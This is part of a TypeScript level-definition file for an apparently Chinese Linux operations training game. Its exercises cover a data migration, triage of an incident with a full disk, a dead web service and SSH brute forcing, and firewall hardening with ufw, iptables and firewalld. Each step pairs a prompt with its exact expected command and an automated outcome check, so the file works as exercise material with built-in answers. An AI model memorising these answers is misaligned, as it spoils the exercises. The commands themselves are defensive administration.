    { id: "cron-watch", title: "🟢 第十六步：让下一次入侵更早被发现", prompt: "收尾：加一条每天早上 6 点跑的巡检任务，把「有人在爆破」这件事变成你早知道的事，而不是安全组告诉你的消息（按 i 进插入模式敲这一行，Esc 后 :wq 安装）。", check: "输出 crontab: installing new crontab", hint: "crontab -e，插入模式敲：0 6 * * * /usr/local/bin/login-audit.sh", command: "crontab -e", action: "vim", vimAppend: "0 6 * * * /usr/local/bin/login-audit.sh", outcome: {"kind":"output","contains":"installing new crontab"} },
  ]},
  { id: 39, title: "迁移：不能停的业务", subtitle: "🚚 公司要换机房，老存储盘下周一必须下线。老板只交代一句：「业务不能停，数据一根毛都不能丢。」给你的窗口是周六凌晨 2:00 到 2:40 —— 四十分钟，做完迁移、校验和切流。", difficulty: 5, icon: "🚚", steps: [
    { id: "df-before", title: "🔵 第一步：先摸清现状", prompt: "迁移之前先看清两边：老业务盘现在多大、用了多少、挂在哪。任何「凭感觉」的迁移都会出事。", check: "输出里能看到 /srv 挂在业务盘上，使用率 72%", hint: "df -h", command: "df -h", action: "df", outcome: {"kind":"output","contains":["/srv","72%"]} },
    { id: "find-large", title: "🔵 第二步：认出数据里的大块头", prompt: "把 /srv/app 下超过 100M 的文件找出来 —— 迁移窗口只有 40 分钟，传输时间基本由它们决定。", check: "列出 /srv/app/orders.db（业务主库）", hint: "find /srv/app -size +100M", command: "find /srv/app -size +100M", action: "find", outcome: {"kind":"output","contains":"orders.db"} },
    { id: "ls-app", title: "🔵 第三步：清点要搬的东西", prompt: "用长格式列出 /srv/app，确认要搬的文件清单和体积：主库、配置、附件目录一个都不能漏。", check: "输出里能看到 orders.db、config.yml 和 uploads/", hint: "ls -lh /srv/app", command: "ls -lh /srv/app", action: "ls-long", outcome: {"kind":"output","contains":["orders.db","config.yml","uploads"]} },
    { id: "tar-backup", title: "🔴 第四步：先打一份完整备份再动手", prompt: "迁移前的铁律：先备份。把整个 /srv/app 打包成 /tmp/app-backup.tar.gz（里面的主库是 root 专属的 640 权限，要 sudo）。", check: "生成 /tmp/app-backup.tar.gz，打包清单里出现 /srv/app/orders.db", hint: "sudo tar -zcvf /tmp/app-backup.tar.gz /srv/app", command: "sudo tar -zcvf /tmp/app-backup.tar.gz /srv/app", action: "tar-create", outcome: { kind: "all" as const, of: [{ kind: "file", path: "/tmp/app-backup.tar.gz" }, { kind: "output", contains: "/srv/app/orders.db" }] } },
    { id: "verify-tar", title: "🔵 第五步：确认备份包真的存在", prompt: "看一眼刚打好的包：在不在、多大。备份没落地就等于没备份。", check: "输出里能看到 app-backup.tar.gz 和它的体积", hint: "ls -lh /tmp/app-backup.tar.gz", command: "ls -lh /tmp/app-backup.tar.gz", action: "ls-long", outcome: {"kind":"output","contains":"app-backup.tar.gz"} },
    { id: "mkdir-data2", title: "🔴 第六步：给新盘准备挂载点", prompt: "新到的 500G SSD（设备 /dev/sde1）要挂到 /data2。先建这个挂载点（/ 属于 root，要 sudo）。", check: "命令静默，ls / 能看到 data2/", hint: "sudo mkdir -p /data2", command: "sudo mkdir -p /data2", action: "mkdir", outcome: { kind: "dir" as const, path: "/data2" } },
    { id: "mount-new", title: "🔴 第七步：挂上新盘", prompt: "把 500G 的 SSD 挂到 /data2，让新家可用。", check: "命令静默；df -h 里能看到 /data2 挂的是 /dev/sde1", hint: "sudo mount /dev/sde1 /data2", command: "sudo mount /dev/sde1 /data2", action: "mount", outcome: { kind: "mounted" as const, path: "/data2", device: "/dev/sde1" } },
    { id: "df-confirm", title: "🔵 第八步：确认新盘就位", prompt: "再查一次磁盘表，确认新盘挂好了、空间足够装下整个业务目录。", check: "输出里能看到 /data2 这个挂载点（使用率 1%）", hint: "df -h", command: "df -h", action: "df", outcome: {"kind":"output","contains":["/data2","1%"]} },
    { id: "copy-app", title: "🔴 第九步：把业务目录整份复制过去", prompt: "用 cp 把 /srv/app 整个目录复制到 /data2（复制目录要加 -r；新盘属于 root，要 sudo）。先复制、别删源，校验通过之后才允许动老数据。", check: "命令静默；ls /data2 能看到 app/，老盘上的 /srv/app 还在", hint: "sudo cp -r /srv/app /data2/", command: "sudo cp -r /srv/app /data2/", action: "cp", outcome: { kind: "all" as const, of: [{ kind: "dir", path: "/data2/app" }, { kind: "dir", path: "/srv/app" }] } },
    { id: "verify-copy", title: "🟢 第十步：校验 —— 少一个字节都不算迁移成功", prompt: "列出新盘上的 /data2/app，确认文件清单和体积跟源目录一一对应，内容也完全一致。", check: "输出里能看到 orders.db、config.yml、uploads，且新盘这份与源目录内容一致", hint: "ls -lh /data2/app", command: "ls -lh /data2/app", action: "ls-long", outcome: { kind: "all" as const, of: [{ kind: "same", src: "/srv/app/orders.db", dst: "/data2/app/orders.db" }, { kind: "same", src: "/srv/app/config.yml", dst: "/data2/app/config.yml" }, { kind: "output", contains: ["orders.db", "uploads"] }] } },
    { id: "fstab-persist", title: "🔴 第十一步：把新盘写进开机挂载表", prompt: "手工挂载重启就消失。用 sudo vim 打开 /etc/fstab，在末尾追加一行：/dev/sde1 /data2 ext4 defaults 0 2（按 i 进插入模式，Esc 后 :wq 保存退出）。", check: "/etc/fstab 里出现 /dev/sde1 /data2 这一行", hint: "sudo vim /etc/fstab，插入模式敲：/dev/sde1 /data2 ext4 defaults 0 2", command: "sudo vim /etc/fstab", action: "vim", vimAppend: "/dev/sde1 /data2 ext4 defaults 0 2", outcome: { kind: "file" as const, path: "/etc/fstab", contains: "/dev/sde1 /data2" } },
    { id: "freeze-old", title: "🔴 第十二步：把老数据冻上", prompt: "校验通过、切流之后，老目录必须防止再被写入，否则两边数据会分叉。把 /srv/app 的权限改成只读（555，r-xr-xr-x）。", check: "命令静默；ls -ld /srv/app 显示 dr-xr-xr-x", hint: "sudo chmod 555 /srv/app", command: "sudo chmod 555 /srv/app", action: "chmod", outcome: { kind: "perm" as const, path: "/srv/app", mode: "dr-xr-xr-x" } },
    { id: "migration-dir", title: "🟡 第十三步：开一份迁移档案", prompt: "迁移必须可追溯。在家目录建一个 migration 目录。", check: "命令静默，ls 能看到 migration/", hint: "mkdir -p migration", command: "mkdir -p migration", action: "mkdir", outcome: { kind: "dir" as const, path: "migration" } },
    { id: "write-report", title: "🟡 第十四步：写下迁移结论", prompt: "往 migration/20260913-report.txt 里写一句结论：migration-verified。", check: "文件内容为 migration-verified", hint: "echo migration-verified > migration/20260913-report.txt", command: "echo migration-verified > migration/20260913-report.txt", action: "redirect", outcome: { kind: "file" as const, path: "migration/20260913-report.txt", contains: "migration-verified" } },
    { id: "final-check", title: "🟢 第十五步：下线前最后一眼", prompt: "老盘下周一才拔，但你现在就要确认它上面数据完好、只是不能再写。列出 /srv/app 下的所有文件。", check: "输出里能看到 orders.db —— 数据还在，老盘可以安心下线", hint: "find /srv/app -type f", command: "find /srv/app -type f", action: "find", outcome: {"kind":"output","contains":["orders.db","config.yml"]} },
    { id: "cron-verify", title: "🟢 第十六步：让系统每天替你校验一次", prompt: "收尾：加一条每天凌晨 5 点跑的巡检任务，自动检查新盘挂载和数据完整性（按 i 进插入模式敲这一行，Esc 后 :wq 安装）。", check: "输出 crontab: installing new crontab", hint: "crontab -e，插入模式敲：0 5 * * * /usr/local/bin/migration-verify.sh", command: "crontab -e", action: "vim", vimAppend: "0 5 * * * /usr/local/bin/migration-verify.sh", outcome: {"kind":"output","contains":"installing new crontab"} },
  ]},
  { id: 40, title: "终局：凌晨四点，三重故障", subtitle: "🧨 04:12。磁盘 97%、Web 服务死了、SSH 正在被爆破 —— 三件事同时砸在你一个人头上。上一任运维就是在这个夜里提的离职。今晚没有第二条防线，你就是防线。", difficulty: 5, icon: "🧨", steps: [
    { id: "df-check", title: "🚨 第一步：先确认哪块盘要死了", prompt: "三件事里先做哪件？先看磁盘 —— 盘写满会让服务、日志、数据库一起崩，它是多米诺骨牌的第一张。", check: "输出里能看到 /data 分区使用率 97%，只剩 1G 可用", hint: "df -h", command: "df -h", action: "df", outcome: {"kind":"output","contains":["Filesystem","/data","97%"]} },
    { id: "find-hog", title: "🚨 第二步：找出把盘吃掉的家伙", prompt: "在 /data 下面找出超过 500M 的文件，锁定占地大户。", check: "列出 big.log 和 database.db 两个超过 500M 的文件", hint: "find /data -size +500M", command: "find /data -size +500M", action: "find", outcome: {"kind":"output","contains":["big.log","database.db"]} },
    { id: "ls-data", title: "🔵 第三步：看清谁是能动的", prompt: "用长格式列出 /data：确认 big.log 有 1.8G。注意 database.db 是业务数据，绝对不能删 —— 能动的只有日志。", check: "输出里能看到 big.log 占 1.8G", hint: "ls -lh /data", command: "ls -lh /data", action: "ls-long", outcome: {"kind":"output","contains":["big.log","1.8G"]} },
    { id: "svc-status", title: "🚨 第四步：确认 Web 服务是死是活", prompt: "磁盘的事先记下来，现在处理用户能看到的：看一眼 nginx 服务状态。", check: "状态显示 inactive (dead)", hint: "systemctl status nginx", command: "systemctl status nginx", action: "service-status", outcome: {"kind":"output","contains":["nginx.service","Active:"]} },
    { id: "svc-restart", title: "🚨 第五步：把服务拉起来", prompt: "确认挂了就立刻重启（要 root 权限）。", check: "命令返回后服务状态变成 active (running)", hint: "sudo systemctl restart nginx", command: "sudo systemctl restart nginx", action: "service-start", outcome: { kind: "service" as const, name: "nginx", status: "Running" } },
    { id: "ps-verify", title: "🟡 第六步：进程才是事实", prompt: "用进程表确认 nginx 的 master / worker 真的回来了，别只信服务状态那一句话。", check: "输出里能看到 nginx: master process 和 nginx: worker process", hint: "ps aux | grep nginx", command: "ps aux | grep nginx", action: "pipe-grep", outcome: {"kind":"output","contains":["nginx: master process","nginx: worker process"]} },
    { id: "ss-verify", title: "🟡 第七步：确认端口对外服务", prompt: "确认 80 端口处于 LISTEN —— 端口听着，用户才真的能打开页面。", check: "输出里能看到 0.0.0.0:80 处于 LISTEN", hint: "ss -tulnp", command: "ss -tulnp", action: "ss-listen", outcome: { kind: "all" as const, of: [{ kind: "service", name: "nginx", status: "Running" }, { kind: "output", contains: ["0.0.0.0:80", "LISTEN"] }] } },
    { id: "log-root-cause", title: "🟡 第八步：翻日志找根因", prompt: "服务起来了不等于事情结束。看 /var/log/nginx/error.log 的最后 10 行，弄清它刚才为什么挂 —— 报告里要写这个。", check: "末尾能看到 [error] 和 connect() failed 之类的具体原因", hint: "tail -n 10 /var/log/nginx/error.log", command: "tail -n 10 /var/log/nginx/error.log", action: "tail", outcome: {"kind":"output","contains":["[error]","connect() failed"]} },
    { id: "grep-attack", title: "🚨 第九步：处理第三件事 —— SSH 正在被爆破", prompt: "磁盘和服务都动过了，现在看安全：在 /var/log/auth.log 里把 Failed 记录全部找出来，看清攻击源。", check: "命中多行 Failed password，来源 IP 都是 203.0.113.7", hint: "grep Failed /var/log/auth.log", command: "grep Failed /var/log/auth.log", action: "grep", outcome: {"kind":"output","contains":["Failed password","203.0.113.7"]} },
    { id: "block-ip", title: "🔴 第十步：把这个 IP 挡在门外", prompt: "用 sudo vim 打开 /etc/hosts.deny，在文件末尾追加一行把它封掉：sshd: 203.0.113.7（按 i 进插入模式，Esc 后 :wq 保存）。", check: "/etc/hosts.deny 里出现 sshd: 203.0.113.7 这一行", hint: "sudo vim /etc/hosts.deny，插入模式敲：sshd: 203.0.113.7", command: "sudo vim /etc/hosts.deny", action: "vim", vimAppend: "sshd: 203.0.113.7", outcome: { kind: "file" as const, path: "/etc/hosts.deny", contains: "sshd: 203.0.113.7" } },
    { id: "lock-shadow", title: "🔴 第十一步：顺手补掉一个更大的洞", prompt: "排查时发现 /etc/shadow（全机密码哈希）竟然是人人都能读的 —— 这比爆破严重得多。把它锁回只有 root 能读写（600）。", check: "命令静默；ls -l /etc/shadow 显示 -rw-------", hint: "sudo chmod 600 /etc/shadow", command: "sudo chmod 600 /etc/shadow", action: "chmod", outcome: { kind: "perm" as const, path: "/etc/shadow", mode: "-rw-------" } },
    { id: "tar-logs", title: "🔴 第十二步：先把日志现场打包留证", prompt: "事故现场在处理完之前先留档：把整个 /var/log 打包成 /tmp/incident-20260911.tar.gz（里面有 root 专属的日志，要 sudo）。", check: "生成 /tmp/incident-20260911.tar.gz，清单里出现 /var/log/auth.log", hint: "sudo tar -zcvf /tmp/incident-20260911.tar.gz /var/log", command: "sudo tar -zcvf /tmp/incident-20260911.tar.gz /var/log", action: "tar-create", outcome: { kind: "all" as const, of: [{ kind: "file", path: "/tmp/incident-20260911.tar.gz" }, { kind: "output", contains: "/var/log/auth.log" }] } },
    { id: "tar-biglog", title: "🔴 第十三步：归档，而不是直接删", prompt: "腾空间前先把证据留下：把 /data/big.log 单独打包成 /tmp/big-log-archive.tar.gz。出事后有人问「日志呢」，你要答得上来。", check: "生成 /tmp/big-log-archive.tar.gz，清单里出现 /data/big.log", hint: "sudo tar -zcvf /tmp/big-log-archive.tar.gz /data/big.log", command: "sudo tar -zcvf /tmp/big-log-archive.tar.gz /data/big.log", action: "tar-create", outcome: { kind: "all" as const, of: [{ kind: "file", path: "/tmp/big-log-archive.tar.gz" }, { kind: "output", contains: "/data/big.log" }] } },
    { id: "rm-biglog", title: "🔴 第十四步：现在可以腾空间了", prompt: "归档完成，删掉那个 1.8G 的巨型日志，让订单系统能继续写盘。", check: "命令静默；ls /data 里已经没有 big.log，database.db 完好无损", hint: "sudo rm /data/big.log", command: "sudo rm /data/big.log", action: "rm", outcome: { kind: "all" as const, of: [{ kind: "file-gone", path: "/data/big.log" }, { kind: "file", path: "/data/database.db" }] } },
    { id: "incident-dir", title: "🟡 第十五步：开事故档案", prompt: "三件事都处理完了，现在写交班材料。在家目录建一个 incident 目录。", check: "命令静默，ls 能看到 incident/", hint: "mkdir -p incident", command: "mkdir -p incident", action: "mkdir", outcome: { kind: "dir" as const, path: "incident" } },
    { id: "attack-evidence", title: "🟡 第十六步：把攻击记录留档", prompt: "把 auth.log 里所有失败记录导出成 incident/attack.txt 交给安全组。", check: "生成 incident/attack.txt，内容里有 203.0.113.7 的失败记录", hint: "grep Failed /var/log/auth.log > incident/attack.txt", command: "grep Failed /var/log/auth.log > incident/attack.txt", action: "redirect", outcome: { kind: "file" as const, path: "incident/attack.txt", contains: "203.0.113.7" } },
    { id: "write-report", title: "🟢 第十七步：写下交班结论", prompt: "往 incident/20260911-final.md 里写一句结论：p1-incident-closed。", check: "文件内容为 p1-incident-closed", hint: "echo p1-incident-closed > incident/20260911-final.md", command: "echo p1-incident-closed > incident/20260911-final.md", action: "redirect", outcome: { kind: "file" as const, path: "incident/20260911-final.md", contains: "p1-incident-closed" } },
    { id: "cron-watch", title: "🟢 第十八步：让这一夜不再重演", prompt: "最后一件事：加一条每 5 分钟跑一次的巡检任务，让磁盘、服务、登录异常都由系统先发现 —— 下一个人不该再经历这样的凌晨四点（按 i 进插入模式敲这一行，Esc 后 :wq 安装）。", check: "输出 crontab: installing new crontab，计划表里出现 */5 * * * * 那一行", hint: "crontab -e，插入模式敲：*/5 * * * * /usr/local/bin/alert-check.sh", command: "crontab -e", action: "vim", vimAppend: "*/5 * * * * /usr/local/bin/alert-check.sh", outcome: {"kind":"output","contains":"installing new crontab"} },
  ]},
  { id: 41, title: "上线前夜：只开一扇门", subtitle: "🛡️ 明天上午 9 点过等保测评。扫描报告就摆在桌上：这台机器对公网开着 6 个端口 —— 数据库 3306、缓存 6379、连去年做演示的 VNC 5900 都还挂在 0.0.0.0 上，扫描器已经连上并读到了版本号。整改窗口只有这一夜。", difficulty: 4, icon: "🛡️", steps: [
    { id: "ss-exposure", title: "🔵 第一步：先看清自己开了多少扇门", prompt: "整改之前先摸底：列出这台机器所有正在监听的 TCP 端口和对应的进程。", check: "输出里能看到 3306、6379、5900 都监听在 0.0.0.0 上", hint: "ss -tulnp", command: "ss -tulnp", action: "ss-listen", outcome: { kind: "output" as const, contains: ["0.0.0.0:3306", "0.0.0.0:6379", "0.0.0.0:5900", "sshd"] } },
    { id: "ufw-inactive", title: "🔴 第二步：确认防火墙根本没在值班", prompt: "这台机器装过 ufw，但从来没人管过它。看一眼它现在的状态（要 root 权限）。", check: "输出 Status: inactive —— 门一直开着，没人守", hint: "sudo ufw status", command: "sudo ufw status", action: "ufw-status", outcome: { kind: "output" as const, contains: "Status: inactive" } },
    { id: "default-deny", title: "🔴 第三步：先把默认策略定成拒绝", prompt: "加固的顺序绝对不能反：先定「默认拒绝入站」，再一条条放行必要的服务。反过来做（先开防火墙再想放行）你第一个被关在门外。", check: "输出 Default incoming policy changed to 'deny'", hint: "sudo ufw default deny incoming", command: "sudo ufw default deny incoming", action: "ufw-default", outcome: { kind: "firewall" as const, defaultIncoming: "deny" as const } },
    { id: "allow-ssh", title: "🔴 第四步：先给自己留一条命", prompt: "默认拒绝一旦生效，忘了放行 SSH 就意味着防火墙一开、你再也连不上这台机器 —— 生产上真有人这么丢过服务器。先放行 SSH（22/tcp）。", check: "输出 Rules updated，规则表里出现 22/tcp 的放行", hint: "sudo ufw allow 22/tcp", command: "sudo ufw allow 22/tcp", action: "ufw-rule", outcome: { kind: "firewall" as const, allow: ["22/tcp"] } },
    { id: "allow-http", title: "🔴 第五步：放行网站", prompt: "业务要能访问：放行 HTTP（80/tcp）。", check: "规则表里出现 80/tcp 的放行", hint: "sudo ufw allow 80/tcp", command: "sudo ufw allow 80/tcp", action: "ufw-rule", outcome: { kind: "firewall" as const, allow: ["80/tcp"] } },
    { id: "allow-https", title: "🔴 第六步：放行 HTTPS", prompt: "还有加密访问：放行 443/tcp。三条放行写完，暴露面就只剩这一扇正门了。", check: "规则表里出现 443/tcp 的放行", hint: "sudo ufw allow 443/tcp", command: "sudo ufw allow 443/tcp", action: "ufw-rule", outcome: { kind: "firewall" as const, allow: ["443/tcp"] } },
    { id: "ufw-enable", title: "🚨 第七步：关门", prompt: "放行清单就绪，现在把防火墙真正开起来 —— 从这一刻起规则才在内核里生效。", check: "输出 Firewall is active and enabled on system startup", hint: "sudo ufw enable", command: "sudo ufw enable", action: "ufw-enable", outcome: { kind: "firewall" as const, enabled: true } },
    { id: "status-verbose", title: "🟡 第八步：看一眼生效后的全景", prompt: "用详细模式复核：状态、默认策略、放行清单三样都要对。", check: "输出 Status: active、Default: deny (incoming)，放行清单里只有 22/80/443", hint: "sudo ufw status verbose", command: "sudo ufw status verbose", action: "ufw-status", outcome: { kind: "output" as const, contains: ["Status: active", "Default: deny (incoming)", "22/tcp", "443/tcp"] } },
    { id: "iptables-truth", title: "🟡 第九步：看看门面背后的内核表", prompt: "ufw 只是门面，真正挡人的是内核里的 iptables。把 INPUT 链用数字格式带行号打出来 —— 你会看到 ufw 放行的每一条，在内核里长什么样。", check: "输出里出现 Chain INPUT (policy DROP)，规则带 dpt:22 和 ufw 的注释", hint: "sudo iptables -L -n --line-numbers", command: "sudo iptables -L -n --line-numbers", action: "iptables-list", outcome: { kind: "output" as const, contains: ["Chain INPUT (policy DROP)", "dpt:22", "ufw: allow 22/tcp"] } },
    { id: "ssh-whitelist", title: "🔴 第十步：SSH 不该对全世界开门", prompt: "22 放行了，但爆破就是从这进来的。用 sudo vim 打开 /etc/hosts.allow，在末尾追加一行，只允许办公网段登录：sshd: 192.168.1.0/24（按 i 进插入模式，Esc 后 :wq 保存）。", check: "/etc/hosts.allow 里出现 sshd: 192.168.1.0/24 这一行", hint: "sudo vim /etc/hosts.allow，插入模式敲：sshd: 192.168.1.0/24", command: "sudo vim /etc/hosts.allow", action: "vim", vimAppend: "sshd: 192.168.1.0/24", outcome: { kind: "file" as const, path: "/etc/hosts.allow", contains: "sshd: 192.168.1.0/24" } },
    { id: "explicit-deny", title: "🟡 第十一步：把裸露的服务明确写进拒绝名单", prompt: "默认拒绝其实已经挡住了这三个端口，但生产上建议显式写出来：一是意图清楚（下一个接手的人一眼看懂为什么不能开），二是万一有人把默认策略改回 allow，这几个也不至于漏出去。三条一起写：3306/tcp、6379/tcp、5900/tcp。", check: "规则表里出现三条 DENY，分别对应 3306、6379、5900", hint: "sudo ufw deny 3306/tcp && sudo ufw deny 6379/tcp && sudo ufw deny 5900/tcp", command: "sudo ufw deny 3306/tcp && sudo ufw deny 6379/tcp && sudo ufw deny 5900/tcp", action: "ufw-rule", outcome: { kind: "firewall" as const, deny: ["3306/tcp", "6379/tcp", "5900/tcp"] } },
    { id: "status-numbered", title: "🟡 第十二步：带编号过一遍总账", prompt: "整改报告要贴规则清单，用带编号的格式打一遍：每条规则前的 [ n] 就是它的编号（以后删规则要按这个编号来）。", check: "输出里每条规则前有 [ n]，能看到 5900/tcp 的 DENY IN", hint: "sudo ufw status numbered", command: "sudo ufw status numbered", action: "ufw-status", outcome: { kind: "output" as const, contains: ["[ 1]", "DENY IN", "5900/tcp"] } },
    { id: "report-dir", title: "🟢 第十三步：开整改报告目录", prompt: "加固完要留档给测评老师看：在家目录建一个 security 目录。", check: "命令静默，ls 能看到 security/", hint: "mkdir -p security", command: "mkdir -p security", action: "mkdir", outcome: { kind: "dir" as const, path: "security" } },
    { id: "save-rules", title: "🔴 第十四步：把内核里正在生效的规则存成文件", prompt: "手工加在 iptables 里的规则重启就没了。把当前生效的整张表存进 /etc/iptables/rules.v4 —— 这是这台机器防火墙的存档。", check: "/etc/iptables/rules.v4 里有 :INPUT DROP 和 --dport 22 的规则", hint: "sudo iptables-save > /etc/iptables/rules.v4", command: "sudo iptables-save > /etc/iptables/rules.v4", action: "iptables-save-file", outcome: { kind: "file" as const, path: "/etc/iptables/rules.v4", contains: "--dport 22" } },
    { id: "write-baseline", title: "🟢 第十五步：写下整改结论", prompt: "往 security/20260912-baseline.md 里写一句结论：security-baseline-applied。", check: "文件内容为 security-baseline-applied", hint: "echo security-baseline-applied > security/20260912-baseline.md", command: "echo security-baseline-applied > security/20260912-baseline.md", action: "redirect", outcome: { kind: "file" as const, path: "security/20260912-baseline.md", contains: "security-baseline-applied" } },
  ]},
  { id: 42, title: "凌晨封城：误封与精确封禁", subtitle: "🚨 03:20。安全组电话把你叫醒：有人在爆破你们所有机器的 SSH。值班同事两小时前跑应急脚本，用 iptables 把整个 203.0.113.0/24 段 DROP 了 —— 而总部 VPN 出口也在那个段里，运维组自己也连不进一部分机器了。天亮前你得把这件事做干净，并把写法在明早要上线的 CentOS 集群上验证一遍。", difficulty: 5, icon: "🚨", steps: [
    { id: "grep-attack", title: "🚨 第一步：先看攻击源", prompt: "别急着动手。先把 /var/log/auth.log 里的失败登录记录找出来，确认攻击到底来自哪个 IP。", check: "命中的失败记录来源都是 203.0.113.7", hint: "grep Failed /var/log/auth.log", command: "grep Failed /var/log/auth.log", action: "grep", outcome: { kind: "output" as const, contains: ["Failed password", "203.0.113.7"] } },
    { id: "ufw-blind", title: "🟡 第二步：先看 ufw —— 它说一切正常", prompt: "看 ufw 状态。诡异的地方就在这：防守工具显示一切正常，可同事们就是连不上 203.0.113 那一段。", check: "ufw 显示 active、只有 22/80 两条放行，看不到任何封禁记录", hint: "sudo ufw status", command: "sudo ufw status", action: "ufw-status", outcome: { kind: "output" as const, contains: ["Status: active", "22/tcp"], notContains: "203.0.113.0/24" } },
    { id: "iptables-truth", title: "🚨 第三步：到内核表里找真相", prompt: "ufw 只是门面 —— 真正决定谁能进来的是内核里的 iptables。带行号打印 INPUT 链，把那条谁都没想到的封禁找出来。", check: "输出里有一条 203.0.113.0/24 的 DROP，行号是 1；22/80 的放行也都在", hint: "sudo iptables -L -n --line-numbers", command: "sudo iptables -L -n --line-numbers", action: "iptables-list", outcome: { kind: "output" as const, contains: ["Chain INPUT (policy DROP)", "DROP", "203.0.113.0/24", "dpt:22"] } },
    { id: "unblock-cidr", title: "🚨 第四步：拆掉误封（先救人）", prompt: "把那条误伤整个网段的规则删掉。别删错 —— 它就在你刚看到的行号 1 上。", check: "命令静默；INPUT 链里不再有 203.0.113.0/24，22/80 的放行一条不少", hint: "sudo iptables -D INPUT 1", command: "sudo iptables -D INPUT 1", action: "iptables-delete", outcome: { kind: "firewall" as const, absent: ["203.0.113.0/24"], allow: ["22/tcp", "80/tcp"] } },
    { id: "verify-unblock", title: "🟡 第五步：确认网段通了、放行还在", prompt: "撤回误封之后立刻复核一遍 INPUT 链：那个网段不该再出现在任何一条规则里，而放行规则一条都不能少。", check: "输出里只剩 ACCEPT 规则，找不到 203.0.113.0/24", hint: "sudo iptables -L INPUT -n --line-numbers", command: "sudo iptables -L INPUT -n --line-numbers", action: "iptables-list", outcome: { kind: "output" as const, contains: ["dpt:22", "dpt:80"], notContains: "203.0.113.0/24" } },
    { id: "deny-attacker", title: "🔴 第六步：现在精确封掉攻击者本人", prompt: "误封撤了，可爆破是真的。这次只封那一个 IP：用 ufw 把 203.0.113.7 加进拒绝名单。", check: "ufw 规则表里出现 203.0.113.7 的 DENY", hint: "sudo ufw deny from 203.0.113.7", command: "sudo ufw deny from 203.0.113.7", action: "ufw-rule", outcome: { kind: "firewall" as const, deny: ["203.0.113.7"] } },
    { id: "office-whitelist", title: "🔴 第七步：给办公网留白名单", prompt: "总部办公网是 192.168.1.0/24。把它单独放行到 22 端口 —— 万一以后再有人一把封一片，至少运维组自己进得来。", check: "规则表里出现 22 ALLOW 192.168.1.0/24", hint: "sudo ufw allow from 192.168.1.0/24 to any port 22", command: "sudo ufw allow from 192.168.1.0/24 to any port 22", action: "ufw-rule", outcome: { kind: "firewall" as const, allowFrom: ["192.168.1.0/24"] } },
    { id: "final-status", title: "🟡 第八步：看一眼封禁后的全景", prompt: "三处改动都落下了，用详细模式确认最终形态：默认拒绝、放行还在、攻击者被拒、办公网白名单在。", check: "输出 Status: active、Default: deny (incoming)、203.0.113.7 和 192.168.1.0/24 都各占一行", hint: "sudo ufw status verbose", command: "sudo ufw status verbose", action: "ufw-status", outcome: { kind: "all" as const, of: [{ kind: "output" as const, contains: ["Status: active", "DENY IN", "203.0.113.7", "192.168.1.0/24"] }, { kind: "firewall" as const, enabled: true, deny: ["203.0.113.7"], allowFrom: ["192.168.1.0/24"] }] } },
    { id: "save-rules", title: "🔴 第九步：把手工规则存盘（下次重启还在）", prompt: "手工加在 iptables / 内核里的东西重启就没了。把当前生效的整张表存进 /etc/iptables/rules.v4。", check: "/etc/iptables/rules.v4 里有 :INPUT DROP 和 --dport 22", hint: "sudo iptables-save > /etc/iptables/rules.v4", command: "sudo iptables-save > /etc/iptables/rules.v4", action: "iptables-save-file", outcome: { kind: "all" as const, of: [{ kind: "file" as const, path: "/etc/iptables/rules.v4", contains: "--dport 22" }, { kind: "file" as const, path: "/etc/iptables/rules.v4", contains: ":INPUT DROP" }] } },
    { id: "fw-state", title: "🟡 第十步：换到 CentOS 的视角", prompt: "明早上线的集群是 CentOS，用的是 firewalld 那一套。先确认它的运行状态。", check: "输出 running", hint: "sudo firewall-cmd --state", command: "sudo firewall-cmd --state", action: "firewalld-state", outcome: { kind: "output" as const, contains: "running" } },
    { id: "fw-list", title: "🟡 第十一步：看清 public 区现在放行了什么", prompt: "列出 firewalld 默认区（public）的全部配置：服务、端口、规则。两家工具的表达方式不一样，先把它的说法看懂。", check: "输出里能看到 public (active) 和 services: / ports: 两行", hint: "sudo firewall-cmd --list-all", command: "sudo firewall-cmd --list-all", action: "firewalld-list", outcome: { kind: "output" as const, contains: ["public (active)", "services:", "ports:"] } },
    { id: "fw-temp-port", title: "🔴 第十二步：先故意踩一次那个坑", prompt: "业务新端口 8080/tcp 要放行。先按最省事的写法加一次（不带 --permanent），然后你亲眼看看会发生什么。", check: "输出 success；--list-ports 里出现 8080/tcp", hint: "sudo firewall-cmd --add-port=8080/tcp", command: "sudo firewall-cmd --add-port=8080/tcp", action: "firewalld-rule", outcome: { kind: "firewall" as const, runtimeOnly: ["8080"] } },
    { id: "fw-reload-loses", title: "🚨 第十三步：reload 一下 —— 端口没了", prompt: "firewalld 的运行时区和永久配置是两本账：reload 会用永久配置重建运行时区。现在执行 reload，然后看端口清单里还剩什么。", check: "reload 之后 8080/tcp 从 --list-ports 里消失了", hint: "sudo firewall-cmd --reload", command: "sudo firewall-cmd --reload", action: "firewalld-reload", outcome: { kind: "all" as const, of: [{ kind: "output" as const, contains: "success" }, { kind: "firewall" as const, absent: ["8080"] }] } },
    { id: "fw-permanent", title: "🔴 第十四步：写进永久配置，再重建一次", prompt: "这次带上 --permanent 写进配置文件，紧接着 reload 让两本账一致 —— 这才是上生产该有的写法。", check: "reload 之后 --list-ports 里 8080/tcp 还在（这次它留下了）", hint: "sudo firewall-cmd --add-port=8080/tcp --permanent && sudo firewall-cmd --reload", command: "sudo firewall-cmd --add-port=8080/tcp --permanent && sudo firewall-cmd --reload", action: "firewalld-rule", outcome: { kind: "firewall" as const, allow: ["8080"], permanent: true } },
    { id: "fw-verify", title: "🟢 第十五步：确认它这次真的留下了", prompt: "最后一次复核：运行时区和永久区都要有 8080/tcp。两个都对，明天才敢照这个写法上线。", check: "两条命令的输出里都能看到 8080/tcp", hint: "sudo firewall-cmd --list-ports && sudo firewall-cmd --permanent --list-ports", command: "sudo firewall-cmd --list-ports && sudo firewall-cmd --permanent --list-ports", action: "firewalld-list", outcome: { kind: "output" as const, contains: "8080/tcp" } },
    { id: "report-dir", title: "🟡 第十六步：开应急档案", prompt: "事故和整改都要留档：在家目录建一个 incident 目录。", check: "命令静默，ls 能看到 incident/", hint: "mkdir -p incident", command: "mkdir -p incident", action: "mkdir", outcome: { kind: "dir" as const, path: "incident" } },
    { id: "write-report", title: "🟢 第十七步：写下封禁结论", prompt: "往 incident/20260912-containment.md 里写一句结论：attacker-blocked-office-whitelisted。", check: "文件内容为 attacker-blocked-office-whitelisted", hint: "echo attacker-blocked-office-whitelisted > incident/20260912-containment.md", command: "echo attacker-blocked-office-whitelisted > incident/20260912-containment.md", action: "redirect", outcome: { kind: "file" as const, path: "incident/20260912-containment.md", contains: "attacker-blocked-office-whitelisted" } },
  ]},

  // ── Phase 9: 工具打磨 (43-46) ──
